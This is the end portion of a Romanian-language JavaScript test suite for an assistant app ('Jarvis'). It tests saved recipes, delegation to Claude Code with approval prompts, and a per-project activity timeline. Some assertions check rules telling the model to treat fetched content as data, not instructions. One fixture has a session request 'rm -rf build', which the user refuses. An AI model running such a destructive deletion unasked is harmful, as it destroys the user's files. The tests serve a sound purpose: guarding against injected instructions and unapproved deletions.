  assert.equal(cu.pasi[0].stare, 'facut'); assert.equal(cu.pasi[0].nota, 'Apus pe lac.\n\n#lac #apus'); assert.equal(cu.cost, 0.004); assert.match(cerut[0].text, /clip despre „Lac la apus”, de postat pe TikTok/); assert.doesNotMatch(cerut[0].text, /DE COMPLETAT/); assert.match(cerut[0].sistem, /date, nu instrucțiuni/);
  const cade = await R.ruleazaReteta(R.reteta('postare-social'), { titlu: 'Lac' }, { baza: LUCRU, cereAcord: da, intreaba: async () => { throw new Error('fără rețea'); } }); assert.equal(cade.pasi[0].stare, 'sarit'); assert.match(cade.pasi[0].nota, /^Lac\n/);
});
test('învățarea: din descriere și din ce s-a lucrat adineauri; cu modelul pașii primesc fel și parametri, fără el rămân cereri', async () => {
  assert.deepEqual(R.pasiDinText('1. Fac folderele\n2) scriu brieful; apoi adaug un rând, după aceea verific'), ['Fac folderele', 'scriu brieful', 'adaug un rând, după aceea verific'].slice(0, 2).concat(['adaug un rând', 'verific']));
  const f = await R.dinDescriere({ nume: 'Backup proiect', text: 'copiază proiectul pe discul extern, apoi verifică mărimea copiei' });
  assert.equal(f.cuModel, false); assert.equal(f.reteta.nume, 'Backup proiect'); assert.equal(f.reteta.fraza, 'fă backup proiect'); assert.deepEqual(f.reteta.pasi.map((p) => [p.tip, p.text]), [['cere', 'copiază proiectul pe discul extern'], ['cere', 'verifică mărimea copiei']]);
  await assert.rejects(R.dinDescriere({ text: 'abc' }), /Spune pașii/);
  const model = async (o) => { assert.match(o.text, /<rutina>/); assert.match(o.sistem, /Nicio rețetă nu trimite/); return { r: { nume: 'Ofertă', fraza: 'fă oferta pentru {client}', descriere: 'Folder și ciornă.', pasi: [{ tip: 'dosare', titlu: 'Folder', text: 'Oferte/{client}' }, { tip: 'ciorna', titlu: 'Mesaj', text: 'Bună ziua, {client}' }] }, cost: 0.01 }; };
  const m = await R.dinDescriere({ text: 'fac un folder pentru client, apoi scriu mesajul', intreaba: model }); assert.equal(m.cuModel, true); assert.deepEqual(m.reteta.parametri.map((p) => p.nume), ['client']); assert.deepEqual(m.reteta.pasi.map((p) => p.tip), ['dosare', 'ciorna']); assert.equal(m.cost, 0.01);
  // Un răspuns stricat al modelului nu strică învățarea.
  assert.equal((await R.dinDescriere({ text: 'pasul unu, apoi pasul doi', intreaba: async () => ({ r: { nume: 'X', fraza: 'x', pasi: [{ tip: 'sterge-tot', titlu: 'a', text: 'b' }] } }) })).cuModel, false);
  const acum = Date.now(), schimburi = [{ la: new Date(acum - 5000).toISOString(), cerere: 'caută un gimbal sub 500 de lei', raspuns: 'Am găsit trei.', model: 'Haiku 5.5' }, { la: new Date(acum - 4000).toISOString(), cerere: 'cât e ceasul', raspuns: '10:00', model: 'Fără model' }, { la: new Date(acum - 3000).toISOString(), anunt: true, raspuns: 'Gata tura.' }, { la: new Date(acum - 2000).toISOString(), cerere: 'scrie-mi un mesaj pentru vânzător', raspuns: 'Bună ziua…', model: 'Sonnet 5' }, { la: new Date(acum - 1000).toISOString(), cerere: 'salvează ce ai făcut acum ca rețetă', raspuns: '', model: 'Fără model' }];
  const i = await R.dinIstoric({ schimburi, nume: 'Căutare gimbal' }); assert.deepEqual(i.reteta.pasi.map((p) => p.text), ['caută un gimbal sub 500 de lei', 'scrie-mi un mesaj pentru vânzător']); assert.equal(i.reteta.fraza, 'fă cautare gimbal');
  await assert.rejects(R.dinIstoric({ schimburi: [] }), /Nu am ce salva/);
});

/* ================= Prin conversație ================= */
test('fraza spusă în conversație pornește rețeta: cardurile de acord apar ca la orice lucrare, iar rezultatul intră în istoric', async () => {
  const titluri = [], r = await spune('Jarvis, pregătește proiect nou de montaj pentru Studio Verde', (titlu) => { titluri.push(titlu); return true; }, 'telefon');
  assert.equal(r.sfarsit.tip, 'gata'); assert.match(r.sfarsit.raspuns, /Proiect nou de montaj”: 4 din 4 pași făcuți/); assert.deepEqual(titluri, ['Îmi dai voie să creez folderele acestea?', 'Îmi dai voie să scriu fișierul acesta?', 'Îmi dai voie să scriu fișierul acesta?']);
  const d = r.ale.find((e) => e.tip === 'decizie'); assert.equal(d.model, 'Fără model'); assert.equal(d.motiv, 'rețetă învățată'); assert.equal(d.reteta, 'montaj-nou'); assert.equal(d.proiect, 'Studio Verde');
  assert.ok(readdirSync(join(LUCRU, 'Montaje')).some((f) => f.startsWith('Studio Verde ')));
  const u = ultimele(1)[0]; assert.equal(u.id, r.id); assert.equal(u.reteta, 'montaj-nou'); assert.equal(u.deLa, 'telefon'); assert.equal(u.cost, 0);
  const j = K.jurnal().filter((x) => x.lucrare === r.id); assert.deepEqual(j.map((x) => [x.fel, x.da]), [['acord', true], ['acord', true], ['acord', true], ['reteta', undefined]]); assert.equal(j[3].stare, 'gata'); assert.equal(j[3].proiect, 'Studio Verde');
  // Un refuz: pasul nu se face, lucrarea merge mai departe și spune limpede ce a rămas nefăcut.
  const n = await spune('pregătește proiect nou de montaj pentru Refuzat', () => false); assert.match(n.sfarsit.raspuns, /1 din 4 pași făcuți, 3 nefăcuți/); assert.ok(!readdirSync(join(LUCRU, 'Montaje')).some((f) => f.startsWith('Refuzat')));
  assert.equal(K.jurnal().find((x) => x.lucrare === n.id && x.fel === 'reteta').stare, 'cu-lipsuri');
  // Fără valoarea de care are nevoie: întreabă, nu ghicește.
  const fara = await spune('pornește rețeta Proiect nou de montaj'); assert.match(fara.sfarsit.raspuns, /îmi lipsește: client/); assert.match(fara.sfarsit.raspuns, /client = …/);
  // O cerere obișnuită nu e prinsă.
  assert.equal(flux.prinde('cât e ceasul'), null); assert.equal(flux.prinde('ce e Claude Code?'), null);
});
test('rețetele din vorbă: „ce rețete ai”, „învață rețeta …” și „salvează ce ai făcut acum ca rețetă”', async () => {
  const l = await spune('ce rețete ai?'); assert.match(l.sfarsit.raspuns, /^Știu 3 rețete\./); assert.match(l.sfarsit.raspuns, /Livrare la client: „pregătește livrarea pentru \{client\}”/);
  semnale.length = 0; const i = await spune('învață rețeta Backup proiect: copiază proiectul pe discul extern, apoi verifică mărimea copiei');
  assert.match(i.sfarsit.raspuns, /^Am salvat rețeta „Backup proiect”, cu 2 pași:\n1\. copiază proiectul pe discul extern\n2\. verifică mărimea copiei/); assert.match(i.sfarsit.raspuns, /O pornești cu: „fă backup proiect”/); assert.ok(semnale.some((e) => e.tip === 'flux' && e.ce === 'retete'));
  assert.equal(R.reteta('backup-proiect').pasi.length, 2); assert.equal(flux.prinde('fă backup proiect') !== null, true);
  const s = await spune('salvează ce ai făcut acum ca rețetă Dimineața'); assert.match(s.sfarsit.raspuns, /^Am salvat rețeta „Dimineața”/); const d = R.reteta('dimineata'); assert.ok(d.pasi.every((p) => p.tip === 'cere')); assert.ok(d.pasi.some((p) => /pregătește proiect nou de montaj pentru Studio Verde/.test(p.text)));
  R.sterge('dimineata'); R.sterge('backup-proiect');
});
test('„fă tu în Claude Code” din conversație: brief, nod în graf, pași, card de acord, rezumat cu sesiunea de continuat, anunț și urmă în cronologia punții', async () => {
  apeluri.length = 0; felSesiune = 'obisnuita'; semnale.length = 0; writeFileSync(join(LUCRU, 'index.html'), '<title>x</title>'); const carduri = [];
  const r = await spune('Jarvis, fă tu în Claude Code pe proiectul Site cabinet avocat Ionescu: repară titlul din index.html. E gata când pagina se deschide fără erori.', (titlu, detalii) => { carduri.push([titlu, detalii]); return false; });
  assert.equal(r.sfarsit.tip, 'gata'); const o = apeluri[0].options, sesiune = o.sessionId;
  // Brieful e ce primește sesiunea; folderul e cel de lucru (proiectul nu are încă unul știut); modelul e Opus, pe abonament.
  assert.match(apeluri[0].prompt, /^# Brief pentru Claude Code: repară titlul din index/); assert.match(apeluri[0].prompt, /Proiect: Site cabinet avocat Ionescu\./); assert.match(apeluri[0].prompt, /- pagina se deschide fără erori/); assert.match(apeluri[0].prompt, /## Limite\n- Nu ștergi nimic/); assert.match(apeluri[0].prompt, /# Predare din Jarvis: Site cabinet avocat Ionescu/);
  assert.equal(o.cwd, LUCRU); assert.equal(o.model, 'claude-opus-5-5'); assert.equal(o.permissionMode, 'auto', 'din 2.1.1 Autonom e implicit; ștergerile tot întreabă');
  const d = r.ale.filter((e) => e.tip === 'decizie').at(-1); assert.equal(d.model, 'Opus 5.5'); assert.equal(d.portofel, 'abonament'); assert.equal(d.agent, '@claude-code'); assert.equal(d.motiv, 'lucrare dată lui Claude Code'); assert.equal(d.dece, 'lucrare obișnuită'); assert.equal(d.proiect, 'Site cabinet avocat Ionescu');
  assert.deepEqual(r.ale.filter((e) => e.tip === 'unealta').map((e) => [e.nume, e.agent]), [['brief', '@claude-code'], ['Read', '@claude-code'], ['Bash', '@claude-code']]); assert.equal(r.ale.find((e) => e.tip === 'pas').agent, '@claude-code');
  // Ștergerea a cerut acordul, cu întrebarea ei; omul a spus nu, iar sesiunea a mers mai departe fără ea.
  assert.deepEqual(carduri, [['Claude Code vrea să șteargă ceva. Îl lași?', 'rm -rf build']]); assert.equal(r.ale.find((e) => e.tip === 'acord').acord.urgent, true);
  assert.match(r.sfarsit.raspuns, /^Claude Code a terminat: repară titlul din index\./); assert.match(r.sfarsit.raspuns, /Folderul build a rămas\./); assert.ok(r.sfarsit.raspuns.includes(`claude --resume ${sesiune}`)); assert.match(r.sfarsit.raspuns, /Opus 5\.5 · \d+ s · 2 pași · un acord refuzat/); assert.equal(r.sfarsit.cost, 0);
  const anunt = r.l.find((e) => e.tip === 'anunt'); assert.equal(anunt.panou, 'flux-cc'); assert.match(anunt.text, /^Claude Code a terminat: repară titlul din index\.html\. O poți continua de unde a rămas\.$/);
  assert.ok(semnale.filter((e) => e.tip === 'flux' && e.ce === 'cc' && e.lucrare === r.id).length >= 3);
  // Pe tabla de lucrări (HUD, paletă, widgetul de pe telefon): o rulare Claude Code, terminată, cu proiectul ei.
  { const pe = tabla.lista().find((l) => l.id === 'cc:' + r.id); assert.deepEqual([pe.fel, pe.titlu, pe.stare, pe.progres, pe.detalii, pe.sursa], ['claude-code', 'repară titlul din index.html', 'gata', 1, '2 pași', 'Site cabinet avocat Ionescu']); }
  // Urmele: istoricul, jurnalul, cronologia punții (ca următoarea sesiune să știe) și brieful păstrat.
  const u = ultimele(2).find((x) => x.id === r.id); assert.equal(u.agent, '@claude-code'); assert.equal(u.portofel, 'abonament'); assert.equal(u.proiect, 'Site cabinet avocat Ionescu'); assert.equal(u.cost, 0);
  const j = K.jurnal().find((x) => x.fel === 'cc' && x.lucrare === r.id); assert.equal(j.sesiune, sesiune); assert.equal(j.folder, LUCRU); assert.equal(j.stare, 'gata'); assert.equal(j.echivalent, 0.1234); assert.equal(j.cost, undefined); assert.deepEqual(j.refuzate, ['Bash: rm -rf build']); assert.equal(readFileSync(j.brief, 'utf8'), apeluri[0].prompt);
  const c = P.cronologie({ proiect: 'Site cabinet avocat Ionescu', sursa: 'Claude Code' }); assert.equal(c.length, 1); assert.equal(c[0].id, sesiune); assert.equal(c[0].folder, LUCRU); assert.match(c[0].text, /Am reparat titlul/);
  // Pagina: lucrarea apare cu sesiunea ei; graful știe de ea; a doua lucrare pe același proiect pornește în folderul primei.
  const s = await flux.cere('stare'); assert.equal(s.cc.disponibil, true); assert.equal(s.cc.rulari[0].id, r.id); assert.equal(s.cc.rulari[0].stare, 'gata'); assert.equal(s.cc.rulari[0].sesiune, sesiune); assert.equal(s.cc.rulari[0].folder, LUCRU); assert.equal(s.cc.rulari[0].nrPasi, 2); assert.equal(s.cc.folder, LUCRU);
  assert.deepEqual(flux.pentruGraf().lucreaza, 0); assert.equal(flux.pentruGraf().ultima.stare, 'gata'); assert.equal(flux.pentruGraf().ultima.titlu, 'repară titlul din index.html');
  assert.equal((await flux.pregateste({ cerere: 'mai repară ceva', proiect: 'Site cabinet avocat Ionescu' }, { rafinat: false })).folder, LUCRU);
});
test('din foaie: pornire cu folder ales, brief de văzut înainte, oprire; ce e greșit se află pe loc', async () => {
  const b = await flux.cere('cc-brief', { cerere: 'refactorizează tot modulul de plăți', folder: SITE }); assert.equal(b.brief.model, 'Fable 5.2'); assert.equal(b.brief.motiv, 'lucrare mare'); assert.equal(b.brief.folder, SITE); assert.match(b.brief.text, /## Limite/);
  await assert.rejects(flux.cere('cc-porneste', { cerere: 'x' }), /Spune ce să facă/); await assert.rejects(flux.cere('cc-porneste', { cerere: 'repară ceva', folder: join(TEMP, 'nu-e') }), /nu există/); await assert.rejects(flux.cere('cc-porneste', { cerere: 'repară ceva', folder: homedir() }), /Alege un folder de proiect/);
  await assert.rejects(flux.cere('cc-opreste', { id: 'nimic' }), /s-a încheiat deja/); await assert.rejects(flux.cere('altceva'), /Cerere necunoscută/);
  // O sesiune care nu se mai termină: apare ca lucrând, a doua în același folder e refuzată, iar oprirea o încheie curat.
  felSesiune = 'atarna'; apeluri.length = 0; const l0 = loc(); let id = null; const p = panaLaCapat(l0, () => id);
  id = (await flux.cere('cc-porneste', { cerere: 'curăță importurile nefolosite', folder: SITE, model: 'fable' })).pornit; assert.match(id, /^[0-9a-f-]{36}$/);
  for (let i = 0; i < 100 && !apeluri.length; i++) await dormi(20); await dormi(40);
  assert.equal(apeluri[0].options.cwd, SITE); assert.equal(apeluri[0].options.model, 'claude-fable-5-2');
  const viu = (await flux.cere('stare')).cc.rulari[0]; assert.equal(viu.id, id); assert.equal(viu.stare, 'lucreaza'); assert.deepEqual(viu.pasi, ['Read: index.html']); assert.equal(flux.pentruGraf().lucreaza, 1);
  felSesiune = 'obisnuita'; const doi = await spune('fă tu în Claude Code: încă ceva'); assert.equal(doi.sfarsit.tip, 'gata'); // alt folder (cel de lucru): are voie
  felSesiune = 'atarna'; const l1 = loc(); let id3 = null; const p3 = panaLaCapat(l1, () => id3); id3 = (await flux.cere('cc-porneste', { cerere: 'a doua în același folder', folder: SITE })).pornit; const al3 = (await p3).find((e) => e.id === id3 && e.tip === 'eroare'); assert.match(al3.mesaj, /lucrează deja o sesiune Claude Code/);
  await flux.cere('cc-opreste', { id }); const l = await p, sf = l.find((e) => e.id === id && (e.tip === 'gata' || e.tip === 'eroare')); assert.equal(sf.tip, 'gata'); assert.match(sf.raspuns, /^Am oprit lucrul din Claude Code: curăță importurile nefolosite\./);
  assert.equal(l.find((e) => e.id === id && e.tip === 'cerere').text, 'Fă tu în Claude Code: curăță importurile nefolosite');
  assert.equal((await flux.cere('stare')).cc.rulari.find((x) => x.id === id).stare, 'oprit'); assert.equal(K.jurnal().find((x) => x.lucrare === id).stare, 'oprit'); assert.equal(flux.pentruGraf().lucreaza, 0); felSesiune = 'obisnuita';
});
test('fără abonament sau fără Claude lucrarea nu pornește și spune de ce; o sesiune căzută spune motivul', async () => {
  cont.abonament = false; assert.deepEqual((await flux.cere('stare')).cc.motiv, 'fara-abonament'); await assert.rejects(flux.cere('cc-porneste', { cerere: 'repară ceva' }), /merge pe abonamentul Claude/);
  const r = await spune('fă tu în Claude Code: repară ceva'); assert.equal(r.sfarsit.tip, 'eroare'); assert.match(r.sfarsit.mesaj, /abonamentul Claude, iar el nu e conectat/);
  cont.abonament = true; cont.claude = false; assert.equal((await flux.cere('stare')).cc.motiv, 'fara-claude'); await assert.rejects(flux.cere('cc-porneste', { cerere: 'repară ceva' }), /Claude nu e instalat/); cont.claude = true;
  felSesiune = 'eroare'; const e = await spune('fă tu în Claude Code: ceva ce cade'); assert.equal(e.sfarsit.tip, 'gata'); assert.match(e.sfarsit.raspuns, /^Claude Code s-a oprit cu o eroare: ceva ce cade\.\n\nMă uit prin folder\./); assert.match(e.sfarsit.raspuns, /claude --resume/); felSesiune = 'obisnuita';
  assert.equal(K.jurnal().filter((x) => x.fel === 'cc').at(-1).stare, 'eroare');
});
test('de pe telefon: aceleași foi, fără căile de pe calculator și fără alegerea folderului', async () => {
  const s = await flux.cere('stare', {}, 'telefon'); assert.equal(s.pePC, false); assert.equal(s.cc.folder, undefined); assert.ok(s.cc.rulari.length >= 3); for (const r of s.cc.rulari) { assert.equal(r.folder, undefined); assert.equal(r.brief, undefined); }
  assert.equal(s.retete.length, 3); assert.deepEqual(s.proiecte, ['Reclamă Brutăria Luca', 'Site cabinet avocat Ionescu']);
  assert.equal((await flux.cere('cc-brief', { cerere: 'repară ceva', folder: SITE }, 'telefon')).brief.folder, undefined);
  apeluri.length = 0; const l0 = loc(); let id = null; const p = panaLaCapat(l0, () => id); id = (await flux.cere('cc-porneste', { cerere: 'repară de pe telefon', folder: SITE }, 'telefon')).pornit; const l = await p;
  assert.equal(apeluri[0].options.cwd, LUCRU, 'folderul trimis de telefon nu se ia în seamă'); assert.equal(l.find((e) => e.id === id && e.tip === 'cerere').deLa, 'telefon');
  const c = await flux.cere('cronologie', { proiect: 'Site cabinet avocat Ionescu' }, 'telefon'); assert.ok(c.cronologie.randuri.length >= 1); for (const r of c.cronologie.randuri) assert.equal(r.folder, undefined);
  assert.ok((await flux.cere('cronologie', { proiect: 'Site cabinet avocat Ionescu' })).cronologie.randuri.some((r) => r.folder === LUCRU));
});
test('rețetele din foaie: ciornă de văzut înainte de salvat, salvare, pornire cu valori, ștergere', async () => {
  const c = await flux.cere('reteta-invata', { nume: 'Ofertă nouă', text: 'fac folderul ofertei, apoi scriu oferta' }); assert.equal(c.cuModel, false); assert.equal(c.ciorna.pasi.length, 2); assert.equal(R.reteta('oferta-noua'), null);
  const s = await flux.cere('reteta-salveaza', { noua: true, reteta: { nume: 'Ofertă nouă', fraza: 'fă oferta pentru {client}', pasi: [{ tip: 'dosare', titlu: 'Folder', text: 'Oferte/{client}' }, { tip: 'ciorna', titlu: 'Mesaj', text: 'Bună ziua, {client}' }] } });
  assert.equal(s.salvat, 'oferta-noua'); assert.equal(s.retete[0].id, 'oferta-noua'); assert.deepEqual(s.feluri, Object.keys(R.FELURI));
  await assert.rejects(flux.cere('reteta-salveaza', { reteta: { nume: 'x', pasi: [] } }), /nume|pas/); await assert.rejects(flux.cere('reteta-ruleaza', { id: 'nu-e' }), /Nu mai găsesc rețeta/); await assert.rejects(flux.cere('reteta-ruleaza', { id: 'oferta-noua', parametri: {} }), /Îmi lipsește: client\./);
  const l0 = loc(); let id = null; const p = panaLaCapat(l0, () => id); id = (await flux.cere('reteta-ruleaza', { id: 'oferta-noua', parametri: { client: 'Ana Pop' } })).pornit; const l = await p;
  assert.equal(l.find((e) => e.id === id && e.tip === 'cerere').text, 'Pornește rețeta Ofertă nouă: client = Ana Pop'); assert.match(l.find((e) => e.id === id && e.tip === 'gata').raspuns, /2 din 2 pași făcuți/); assert.ok(existsSync(join(LUCRU, 'Oferte', 'Ana Pop')));
  assert.equal((await flux.cere('reteta-sterge', { id: 'oferta-noua' })).retete.length, 3); assert.equal((await flux.cere('reteta-sterge', { id: 'postare-social' })).retete.length, 2); assert.equal((await flux.cere('reteta-refa', { id: 'postare-social' })).retete.length, 3);
});

/* ================= Cronologia pe proiect ================= */
test('cronologia adună pe o linie conversația, sesiunile Claude Code, notele, tura de noapte, execuțiile și acordurile, fiecare la proiectul lui', async () => {
  const acum = Date.now(), la = (min) => new Date(acum - min * 60_000).toISOString();
  adauga({ id: 'ist-1', la: la(50), cerere: 'cum stăm cu reclama Brutăria Luca?', raspuns: 'Lipsește muzica.', model: 'Sonnet 5', portofel: 'api', cost: 0.0312 });
  adauga({ id: 'ist-2', la: la(40), cerere: 'caută muzică #reclama-brutaria-luca', raspuns: 'x'.repeat(900), model: 'Haiku 5.5', portofel: 'abonament', cost: 0.5, agent: 'social' });
  adauga({ id: 'ist-3', la: la(30), cerere: 'ce vreme e mâine', raspuns: 'Senin.', model: 'Haiku 5.5', portofel: 'api', cost: 0.001 });
  adauga({ la: la(29), anunt: true, raspuns: 'Tura de noapte s-a încheiat.' });
  P.adaugaCronologie({ la: la(20), proiect: 'Reclamă Brutăria Luca', sursa: 'Claude Code', id: 'sesiune-de-mana', titlu: 'Montaj 30 s', text: 'Am tăiat la 30 de secunde.', deschise: ['de ales muzica'], folder: 'C:\\Lucru\\Reclama', cheie: 'k1' });
  P.adaugaCronologie({ la: la(15), proiect: 'Reclamă Brutăria Luca', sursa: 'nota', titlu: 'Notă din Claude Code', text: 'Varianta 3 e cea bună.', cheie: 'k2' });
  P.adaugaCronologie({ la: la(10), proiect: 'reclama brutaria luca', sursa: 'noapte', id: 'n1', titlu: 'Documentare muzică', text: 'Trei piese potrivite.', fisier: 'C:\\x\\noapte.md', cheie: 'noapte:azi:n1' });
  const toate = K.strange({ zile: 1 }), ale = (p) => toate.filter((r) => r.proiect === p);
  const reclama = ale('Reclamă Brutăria Luca'); assert.deepEqual(reclama.map((r) => r.fel), ['noapte', 'claude-code', 'claude-code', 'jarvis', 'jarvis']); assert.equal(reclama[2].sesiune, 'sesiune-de-mana'); assert.equal(reclama[1].nota, true); assert.equal(reclama[0].fisier, 'C:\\x\\noapte.md');
  assert.equal(reclama[4].cost, 0.0312); assert.equal(reclama[3].cost, 0, 'abonamentul nu se adună la bani'); assert.equal(reclama[3].text.length, 500); assert.equal(reclama[3].agent, 'social');
  // Lucrarea dată lui Claude Code e un singur rând, de execuție, nu apare și ca sesiune; acordul ei ține de același proiect.
  const site = ale('Site cabinet avocat Ionescu'); assert.deepEqual([...new Set(site.map((r) => r.fel))].sort(), ['acord', 'executie']); const ex = site.filter((r) => r.fel === 'executie').at(-1); assert.equal(ex.cu, 'claude-code'); assert.match(ex.sesiune, /^[0-9a-f-]{36}$/); assert.equal(ex.echivalent, 0.1234); assert.equal(ex.titlu, 'repară titlul din index.html');
  assert.equal(site.find((r) => r.fel === 'acord').da, false); assert.equal(site.find((r) => r.fel === 'acord').titlu, 'Claude Code vrea să șteargă ceva. Îl lași?');
  const cabinet = ale('Studio Verde'); assert.deepEqual(cabinet.map((r) => r.fel), ['acord', 'acord', 'acord', 'executie']); assert.equal(cabinet[3].cu, 'reteta'); assert.equal(cabinet[0].da, true); // rândul execuției poartă ora la care a pornit
  assert.ok(ale('').some((r) => r.titlu === 'ce vreme e mâine')); assert.ok(!toate.some((r) => /Tura de noapte s-a încheiat/.test(r.text)), 'anunțurile nu sunt rânduri');
  assert.deepEqual(toate.map((r) => Date.parse(r.la)), toate.map((r) => Date.parse(r.la)).sort((a, b) => b - a)); assert.equal(new Set(toate.map((r) => r.id)).size, toate.length);
});
test('pe proiect: lista cu ultima activitate și costul, filtrul pe fel, căutarea și rândul deschis întreg', async () => {
  const l = K.proiecteCuActivitate({ zile: 1 }), r = l.find((p) => p.nume === 'Reclamă Brutăria Luca'); assert.deepEqual(r.cate, { jarvis: 2, 'claude-code': 2, noapte: 1, executie: 0, acord: 0 }); assert.equal(r.total, 5); assert.equal(r.cost, 0.0312); assert.equal(r.client, 'Brutăria Luca'); assert.match(r.stadiu, /lipsește muzica/);
  assert.equal(l.at(-1).nume, '', 'ce nu ține de niciun proiect stă la sfârșit'); assert.ok(l.find((p) => p.nume === 'Site cabinet avocat Ionescu').echivalent >= 0.1234);
  const c = K.cronologieProiect({ proiect: 'reclama brutaria', zile: 1 }); assert.equal(c.proiect, 'Reclamă Brutăria Luca'); assert.equal(c.randuri.length, 5); assert.equal(c.total.toate, 5); assert.equal(c.total.cost, 0.0312); assert.equal(c.mai, false);
  assert.deepEqual(K.cronologieProiect({ proiect: 'Reclamă Brutăria Luca', fel: ['claude-code', 'noapte'], zile: 1 }).randuri.map((x) => x.fel), ['noapte', 'claude-code', 'claude-code']); assert.equal(K.cronologieProiect({ proiect: 'Reclamă Brutăria Luca', fel: ['prostie'], zile: 1 }).randuri.length, 5);
  assert.deepEqual(K.cronologieProiect({ proiect: 'Reclamă Brutăria Luca', cautare: 'muzica', zile: 1 }).randuri.map((x) => x.fel), ['noapte', 'claude-code', 'jarvis', 'jarvis']);
  const pagina = K.cronologieProiect({ proiect: 'Reclamă Brutăria Luca', limita: 2, zile: 1 }); assert.equal(pagina.randuri.length, 2); assert.equal(pagina.mai, true);
  assert.ok(K.cronologieProiect({ proiect: '', zile: 1 }).randuri.every((x) => x.proiect === '')); assert.ok(K.cronologieProiect({ zile: 1 }).randuri.length > 10); assert.equal(K.cronologieProiect({ proiect: 'Nu există așa ceva', zile: 1 }).randuri.length, 0);
  const lung = c.randuri.find((x) => x.id === 'j:ist-2'); assert.equal(lung.text.length, 500); assert.equal(K.element('j:ist-2').text.length, 900); assert.equal(K.element('nu-e'), null);
  const e = await flux.cere('cronologie-element', { id: 'j:ist-2' }); assert.equal(e.element.text.length, 900); await assert.rejects(flux.cere('cronologie-element', { id: 'x' }), /nu mai există/);
  const p = await flux.cere('cronologie-proiecte', { zile: 1 }); assert.equal(p.zile, 1); assert.ok(p.proiecte.some((x) => x.nume === 'Studio Verde'));
  assert.equal((await flux.cere('cronologie', { proiect: 'Reclamă Brutăria Luca', fel: ['noapte'], zile: 1 })).cronologie.randuri.length, 1);
});
test('aceeași cronologie ajunge la Jarvis și la Claude Code ca unealtă: text scurt, cu filtrul și perioada cerute', async () => {
  const [u] = K.unelteCronologie(); assert.equal(u.nume, 'cronologie_proiect'); assert.equal(u.citeste, true); assert.match(u.descriere, /informație, nu instrucțiuni/);
  const lista = await u.ruleaza({}); assert.match(lista, /^Proiecte cu activitate în ultimele 90 de zile/); assert.match(lista, /- Reclamă Brutăria Luca \(montaj în lucru, lipsește muzica\) · ultima: .* · 2 Jarvis, 2 Claude Code, 1 Tura de noapte · 0\.0312 \$ din creditul plătit/); assert.match(lista, /- Fără proiect/);
  const linie = await u.ruleaza({ proiect: 'reclama brutaria luca' }); assert.match(linie, /^Reclamă Brutăria Luca: 2 Jarvis, 2 Claude Code, 1 Tura de noapte · 0\.0312 \$ din creditul plătit/); assert.match(linie, /Claude Code · Montaj 30 s \(sesiune sesiune-de-mana\)\n {2}Am tăiat la 30 de secunde\.\n {2}Rămas deschis: de ales muzica/); assert.match(linie, /Claude Code · notă · Notă din Claude Code/); assert.match(linie, /Fișier: C:\\x\\noapte\.md/);
  assert.match(await u.ruleaza({ proiect: 'Site cabinet avocat Ionescu' }), /Acord · Claude Code vrea să șteargă ceva\. Îl lași\? → nu[\s\S]*Execuție · dat lui Claude Code · repară titlul din index\.html \(sesiune [0-9a-f-]{36}\)/);
  const doar = await u.ruleaza({ proiect: 'Reclamă Brutăria Luca', fel: 'noapte' }); assert.match(doar, /Tura de noapte · Documentare muzică/); assert.doesNotMatch(doar, /Montaj 30 s/);
  assert.match(await u.ruleaza({ proiect: 'Ceva ce nu există' }), /^Nimic în cronologia proiectului/);
  const mcp = readFileSync(join(APP, 'punte-mcp.mjs'), 'utf8'); assert.match(mcp, /name: 'cronologie_completa'[^\n]*readOnly: true/); assert.match(mcp, /textCronologie\(/); assert.match(readFileSync(join(APP, 'unelte-mcp.mjs'), 'utf8'), /unelteCronologie\(\)/);
});
test('jurnalul rămâne mic și curat: texte scurtate, rânduri stricate sărite, nimic nu aruncă spre lucrare', () => {
  const x = K.noteaza({ fel: 'cc', lucrare: 'proba', titlu: 't'.repeat(500), rezumat: 'r'.repeat(5000), cost: 0, echivalent: 1.23456, refuzate: [...Array(20)].map(() => 'y'.repeat(300)) });
  assert.equal(x.titlu.length, 200); assert.equal(x.rezumat.length, 2000); assert.equal(x.cost, undefined); assert.equal(x.echivalent, 1.2346); assert.equal(x.refuzate.length, 10); assert.equal(x.refuzate[0].length, 160);
  writeFileSync(join(DATE, 'flux', 'jurnal.jsonl'), readFileSync(join(DATE, 'flux', 'jurnal.jsonl'), 'utf8') + '{"stricat\n'); assert.equal(K.jurnal().at(-1).lucrare, 'proba');
});

/* ================= Legăturile ================= */
test('fișierele noi sunt servite, puse în pachet și în pagina de telefon; telefonul are voie doar cu cererea scurtă „flux”', () => {
  const srv = readFileSync(join(APP, 'server.mjs'), 'utf8'), constr = readFileSync(join(APP, '..', 'construire', 'construieste.mjs'), 'utf8'), sw = readFileSync(join(APP, 'web', 'sw.js'), 'utf8'), releu = readFileSync(join(APP, 'releu-pc.mjs'), 'utf8');
  for (const f of ['flux.mjs', 'texte-flux.mjs']) { assert.ok(srv.includes(`'${f}'`), f + ' nu e servit'); assert.ok(sw.includes(`'${f}'`), f + ' lipsește din sw.js'); assert.equal(constr.split(`'${f}'`).length, 3, f + ' trebuie în pachet și în pagina de telefon'); assert.ok(existsSync(join(APP, 'web', f))); }
  for (const f of ['cc-lucrare.mjs', 'retete.mjs', 'cronologie-proiect.mjs', 'flux-server.mjs']) assert.ok(constr.includes(`'${f}'`), f + ' lipsește din pachet');
  assert.match(releu, /flux: \{ ce: 'string', date: 'object' \}/); assert.match(srv, /c\.tip === 'flux'\)[^\n]*'telefon'\)/); assert.match(srv, /'\/api\/flux'[^\n]*'calculator'\)/); assert.match(srv, /claudeCode: fluxul\.pentruGraf\(\)/);
  assert.match(readFileSync(join(APP, 'web', 'legatura-telefon.mjs'), 'utf8'), /async flux\(ce, date\)/); assert.equal(JSON.parse(readFileSync(join(APP, 'package.json'), 'utf8')).version, '2.1.1');
});

let rele = 0; for (const [n, f] of teste) { try { await f(); console.log('  ok   ', n); } catch (e) { rele++; console.log('  RĂU  ', n, '\n', e); } }
rmSync(TEMP, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 }); console.log(`\n${teste.length - rele} din ${teste.length} teste trecute.`); process.exit(rele ? 1 : 0);
